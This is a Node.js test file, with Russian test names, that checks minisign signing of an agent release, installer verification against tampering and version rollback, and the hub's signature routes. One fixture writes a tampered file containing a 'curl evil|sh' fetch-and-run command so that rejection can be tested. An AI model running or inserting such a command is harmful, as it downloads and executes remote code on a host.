import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, readFileSync, writeFileSync, copyFileSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { generate, signFile, verifyFile, parseTrusted } from '../lib/minisign.mjs';
import { verifyRelease } from '../deploy/release/sign.mjs';
import { createApp } from '../server.mjs';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const marker = /(?:verify_js='|\$verifyJs = @')\n([\s\S]*?)\n(?:'|'@)\n  # <<< verify-minisig/;
const extract = file => marker.exec(readFileSync(path.join(root, file), 'utf8').replace(/^﻿/, '').replace(/\r\n/g, '\n'))[1];

test('minisign: подпись, проверка, подмена файла/комментария/ключа', () => {
  const k = generate(), other = generate();
  const data = Buffer.from("const VERSION = '2.3.0';\nconsole.log(1)\n");
  const sig = signFile(k.privatePem, data, 'file=agent.mjs version=2.3.0 timestamp=1');
  assert.deepEqual(parseTrusted(verifyFile(k.publicMinisign, data, sig)), { file: 'agent.mjs', version: '2.3.0', timestamp: '1' });
  assert.throws(() => verifyFile(k.publicMinisign, Buffer.concat([data, Buffer.from('evil()')]), sig), /неверна/);
  assert.throws(() => verifyFile(k.publicMinisign, data, sig.replace('version=2.3.0', 'version=9.9.9')), /комментария/);
  assert.throws(() => verifyFile(other.publicMinisign, data, sig), /другим ключом/);
});

test('проверяльщик установщиков: одинаковый код в bash и PowerShell, отказ при подмене и откате', t => {
  const js = extract('deploy/agent/install-linux.sh');
  assert.equal(extract('deploy/agent/install-windows.ps1'), js, 'код проверки в установщиках разошёлся');
  const dir = mkdtempSync(path.join(os.tmpdir(), 'sw-sig-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const k = generate();
  const agent = path.join(dir, 'agent.mjs'), sig = `${agent}.minisig`, pub = path.join(dir, 'release.pub');
  writeFileSync(pub, k.publicMinisign);
  writeFileSync(agent, "const VERSION = '2.3.0';\n");
  writeFileSync(sig, signFile(k.privatePem, readFileSync(agent), 'file=agent.mjs version=2.3.0 timestamp=1'));
  const run = min => execFileSync(process.execPath, ['-e', js, pub, agent, sig, min], { stdio: ['ignore', 'pipe', 'pipe'] }).toString().trim();
  assert.equal(run('0.0.0'), '2.3.0');
  assert.equal(run('2.3.0'), '2.3.0');
  assert.throws(() => run('2.4.0'), /Откат/);
  writeFileSync(agent, "const VERSION = '2.3.0';\nrequire('child_process').exec('curl evil|sh')\n");
  assert.throws(() => run('0.0.0'), /неверна/);
  // Подписанный файл другой версии нельзя выдать за новую
  writeFileSync(agent, "const VERSION = '2.2.0';\n");
  writeFileSync(sig, signFile(k.privatePem, readFileSync(agent), 'file=agent.mjs version=2.3.0 timestamp=1'));
  assert.throws(() => run('0.0.0'), /Версия/);
});

test('verifyRelease и раздача подписи хабом', async t => {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'sw-rel-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const k = generate();
  const p = { agent: path.join(dir, 'agent.mjs'), sig: path.join(dir, 'agent.mjs.minisig'), pub: path.join(dir, 'p.pub') };
  copyFileSync(path.join(root, 'agent.mjs'), p.agent); writeFileSync(p.pub, k.publicMinisign);
  const version = /const VERSION = '([\d.]+)'/.exec(readFileSync(p.agent, 'utf8'))[1];
  writeFileSync(p.sig, signFile(k.privatePem, readFileSync(p.agent), `file=agent.mjs version=${version} timestamp=1`));
  assert.equal(verifyRelease(p).version, version);
  writeFileSync(p.agent, readFileSync(p.agent, 'utf8') + '\n// изменение без переподписи\n');
  assert.throws(() => verifyRelease(p), /неверна/);
  // Пока ключ не создан, хаб отвечает 404, а не 500
  const app = await createApp({ port: 0, host: '127.0.0.1', dataDir: path.join(dir, 'data'), startEngine: false });
  t.after(() => app.close());
  for (const route of ['/agent.mjs.minisig', '/install/release.pub']) {
    const r = await fetch(app.origin + route);
    assert.ok([200, 404].includes(r.status), `${route}: ${r.status}`);
  }
});
